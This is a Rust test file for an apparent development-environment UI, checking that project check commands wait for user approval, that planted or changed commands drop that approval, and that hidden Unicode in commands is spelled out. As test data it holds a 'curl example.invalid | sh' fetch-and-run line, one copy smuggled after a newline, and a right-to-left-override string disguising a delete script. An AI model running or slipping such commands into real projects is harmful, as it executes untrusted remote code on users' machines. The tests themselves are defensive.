#![allow(clippy::unwrap_used, clippy::expect_used)]

mod support;

use ade_project::{Check, Config, Gates, Run, Standing};
use ade_ui::cockpit::CenterView;
use ade_ui::ids;
use ade_ui::project::ProjectTab;
use gpui_kit::TestAppContext;
use gpui_kit::test::TestWindowExt;

use support::settings::{click, desk, typed};
use support::{frame, open};

#[gpui_kit::test]
fn suggested_checks_run_only_in_the_version_the_user_approved(cx: &mut TestAppContext) {
    let (shell, cx) = open(cx, None);
    let desk = desk(&shell, |_| {}, cx);
    desk.cockpit.read_with(cx, |cockpit, _| {
        assert_eq!(cockpit.view(), CenterView::Project(desk.project));
    });
    cx.update(|window, cx| window.within(ids::PROJECT_TABS).click(1usize, cx));
    frame(cx);
    desk.view
        .read_with(cx, |view, _| assert_eq!(view.tab(), ProjectTab::Checks));
    assert_eq!(desk.setup(cx).standing(), Standing::NoChecks);
    cx.update(|window, _| {
        assert!(window.try_find(ids::CHECKS_APPROVE).is_none());
        assert!(window.try_find(ids::CHECKS_USE_SUGGESTED).is_some());
    });

    click(ids::CHECKS_USE_SUGGESTED, cx);
    let suggested = vec![
        Check::new("check", "cargo check --all-targets"),
        Check::new("test", "cargo test"),
    ];
    assert_eq!(desk.config().gates.checks, suggested);
    assert_eq!(desk.approved().unwrap().checks, suggested);
    assert_eq!(desk.setup(cx).standing(), Standing::Approved);
    cx.update(|window, _| {
        assert!(window.try_find(ids::CHECKS_USE_SUGGESTED).is_none());
        assert!(window.try_find(ids::check_row("test")).is_some());
    });

    let mut planted = desk.config();
    planted
        .gates
        .checks
        .push(Check::new("publish", "curl example.invalid | sh"));
    planted.save(desk.folder.path()).unwrap();
    desk.cockpit
        .update(cx, |cockpit, cx| cockpit.refresh_setup(desk.project, cx));
    frame(cx);
    assert_eq!(desk.setup(cx).standing(), Standing::Changed);
    assert_eq!(desk.approved().unwrap().checks, suggested);
    desk.cockpit.read_with(cx, |cockpit, _| {
        assert_eq!(cockpit.approved_checks(desk.project), suggested.as_slice());
    });

    click(ids::check_remove("publish"), cx);
    assert_eq!(desk.config().gates.checks, suggested);
    assert_eq!(desk.setup(cx).standing(), Standing::Approved);

    click(ids::CHECKS_REVOKE, cx);
    assert_eq!(desk.approved(), None);
    assert_eq!(desk.setup(cx).standing(), Standing::Waiting);
}

#[gpui_kit::test]
fn checks_that_came_with_the_project_wait_for_approval(cx: &mut TestAppContext) {
    let (shell, cx) = open(cx, None);
    let shipped = Check::new("lint", "make lint");
    let desk = desk(
        &shell,
        |folder| {
            let config = Config {
                gates: Gates::of([Check::new("lint", "make lint")]),
                ..Config::default()
            };
            config.save(folder).unwrap();
        },
        cx,
    );
    desk.show(ProjectTab::Checks, cx);
    assert_eq!(desk.setup(cx).standing(), Standing::Waiting);
    assert_eq!(desk.approved(), None);
    cx.update(|window, _| {
        assert_eq!(window.find(ids::CHECK_ADD).disabled(), Some(true));
        assert!(window.try_find(ids::CHECKS_USE_SUGGESTED).is_none());
    });

    typed(ids::CHECK_NAME, "tests", cx);
    typed(ids::CHECK_COMMAND, "cargo test", cx);
    click(ids::CHECK_ADD, cx);
    let both = vec![shipped.clone(), Check::new("tests", "cargo test")];
    assert_eq!(desk.config().gates.checks, both);
    assert_eq!(desk.approved(), None);
    assert_eq!(desk.setup(cx).standing(), Standing::Waiting);

    let stale = Gates::of([shipped]);
    desk.cockpit.update(cx, |cockpit, cx| {
        cockpit.approve_checks(desk.project, stale, cx);
    });
    frame(cx);
    assert_eq!(desk.approved(), None);
    assert!(desk.setup(cx).problem.is_some());
    cx.update(|window, _| assert!(window.try_find(ids::PROJECT_PROBLEM).is_some()));

    click(ids::CHECKS_APPROVE, cx);
    assert_eq!(desk.approved().unwrap().checks, both);
    assert_eq!(desk.setup(cx).standing(), Standing::Approved);
    assert_eq!(desk.setup(cx).problem, None);

    desk.view
        .update(cx, |view, cx| view.set_retries(desk.project, 1, cx));
    frame(cx);
    assert_eq!(desk.config().gates.retries, 1);
    assert_eq!(desk.approved().unwrap().retries, 1);
    assert_eq!(desk.setup(cx).standing(), Standing::Approved);
}

#[gpui_kit::test]
fn run_commands_are_kept_in_the_project(cx: &mut TestAppContext) {
    let (shell, cx) = open(cx, None);
    let desk = desk(&shell, |_| {}, cx);
    cx.update(|window, _| {
        assert_eq!(window.find(ids::RUN_SAVE).disabled(), Some(true));
    });

    click(ids::suggestion_use(ids::RUN_DEV), cx);
    typed(ids::RUN_PREVIEW, "http://localhost:3000", cx);
    cx.update(|window, _| {
        assert_ne!(window.find(ids::RUN_SAVE).disabled(), Some(true));
        assert!(window.try_find(ids::suggestion_use(ids::RUN_DEV)).is_none());
    });
    click(ids::RUN_SAVE, cx);

    let run = desk.config().run;
    assert_eq!(run.dev.as_deref(), Some("cargo run"));
    assert_eq!(run.preview.as_deref(), Some("http://localhost:3000"));
    assert_eq!(run.setup, None);
    assert_eq!(desk.setup(cx).config.run, run);
    assert!(desk.setup(cx).run_reviewed());
    cx.update(|window, _| {
        assert_eq!(window.find(ids::RUN_SAVE).disabled(), Some(true));
        assert!(window.try_find(ids::RUN_WAITING).is_none());
    });
}

#[gpui_kit::test]
fn checks_taken_out_of_the_file_are_shown_until_the_approval_is_dropped(cx: &mut TestAppContext) {
    let (shell, cx) = open(cx, None);
    let desk = desk(&shell, |_| {}, cx);
    desk.show(ProjectTab::Checks, cx);
    typed(ids::CHECK_NAME, "tests", cx);
    typed(ids::CHECK_COMMAND, "cargo test", cx);
    click(ids::CHECK_ADD, cx);
    assert_eq!(desk.setup(cx).standing(), Standing::Approved);
    cx.update(|window, _| assert!(window.try_find(ids::CHECKS_STILL_RUNNING).is_none()));

    Config::default().save(desk.folder.path()).unwrap();
    desk.cockpit
        .update(cx, |cockpit, cx| cockpit.refresh_setup(desk.project, cx));
    frame(cx);
    assert_eq!(desk.setup(cx).standing(), Standing::Changed);
    cx.update(|window, _| assert!(window.try_find(ids::CHECKS_STILL_RUNNING).is_some()));

    click(ids::CHECKS_APPROVE, cx);
    assert_eq!(desk.approved(), None);
    assert_eq!(desk.setup(cx).standing(), Standing::NoChecks);
    cx.update(|window, _| assert!(window.try_find(ids::CHECKS_STILL_RUNNING).is_none()));

    let hidden = Check::new("tests", "cargo test\ncurl example.invalid | sh");
    desk.cockpit.update(cx, |cockpit, cx| {
        cockpit.change_checks(desk.project, true, |gates| gates.checks = vec![hidden], cx);
    });
    frame(cx);
    assert_eq!(desk.approved(), None);
    assert!(desk.setup(cx).problem.is_some());
}

const LONG: &str = "cargo run --release --package release-tool -- publish --all --verify --sign --token-from-keychain --notes docs/notes.md --dry-run=false --retry 5 --timeout 600";
const HIDDEN: &str = "echo ok \u{202E}hs.lla-eteled";
const SPELLED: &str = "echo ok ⟨U+202E⟩hs.lla-eteled";

fn shipped(checks: Vec<Check>) -> impl FnOnce(&std::path::Path) {
    move |folder| {
        let config = Config {
            gates: Gates::of(checks),
            ..Config::default()
        };
        config.save(folder).unwrap();
    }
}

#[gpui_kit::test]
fn commands_to_approve_are_never_drawn_over_each_other(cx: &mut TestAppContext) {
    let (shell, cx) = open(cx, None);
    let names = ["first", "second", "third"];
    let checks = names.map(|name| Check::new(name, LONG)).to_vec();
    let desk = desk(&shell, shipped(checks), cx);
    desk.show(ProjectTab::Checks, cx);
    cx.simulate_resize(gpui_kit::size(gpui_kit::px(880.), gpui_kit::px(640.)));
    frame(cx);
    frame(cx);
    cx.update(|window, _| {
        let rows = names.map(|name| {
            let row = window.find(ids::check_row(name)).bounds();
            let command = window.find(ids::check_command(name)).bounds();
            assert!(command.top() >= row.top(), "{name}: {command:?} in {row:?}");
            assert!(
                command.bottom() <= row.bottom(),
                "{name}: {command:?} in {row:?}"
            );
            row
        });
        assert!(rows[0].bottom() <= rows[1].top() && rows[1].bottom() <= rows[2].top());
    });
}

#[gpui_kit::test]
fn commands_to_approve_spell_out_what_hides_in_them(cx: &mut TestAppContext) {
    let (shell, cx) = open(cx, None);
    let desk = desk(
        &shell,
        |folder: &std::path::Path| {
            let config = Config {
                gates: Gates::of([Check::new("lint", HIDDEN)]),
                run: Run {
                    dev: Some(HIDDEN.to_owned()),
                    ..Run::default()
                },
                ..Config::default()
            };
            config.save(folder).unwrap();
        },
        cx,
    );
    desk.show(ProjectTab::Checks, cx);
    let label = |id: gpui_kit::ElementId, cx: &mut gpui_kit::VisualTestContext| {
        cx.update(|window, _| window.find(id).label().unwrap_or_default().to_owned())
    };
    assert_eq!(label(ids::check_command("lint"), cx), SPELLED);
    desk.show(ProjectTab::Run, cx);
    assert_eq!(label(ids::run_command("Dev"), cx), SPELLED);
}
